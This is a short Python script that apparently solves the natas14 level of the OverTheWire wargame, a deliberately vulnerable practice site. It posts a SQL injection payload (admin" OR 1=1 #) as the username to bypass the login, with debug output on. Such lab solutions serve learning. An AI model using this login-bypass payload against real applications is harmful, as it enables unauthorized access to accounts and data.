import requests

URL = "http://natas14.natas.labs.overthewire.org"
AUTH = ("natas14", "<password>")

USERNAME = 'admin" OR 1=1 #'

def inspect():
    data={"username": USERNAME, "password": "password"}
    response = requests.post(url=URL+"?debug=true", auth=AUTH, data=data)
    print(response.text)

inspect()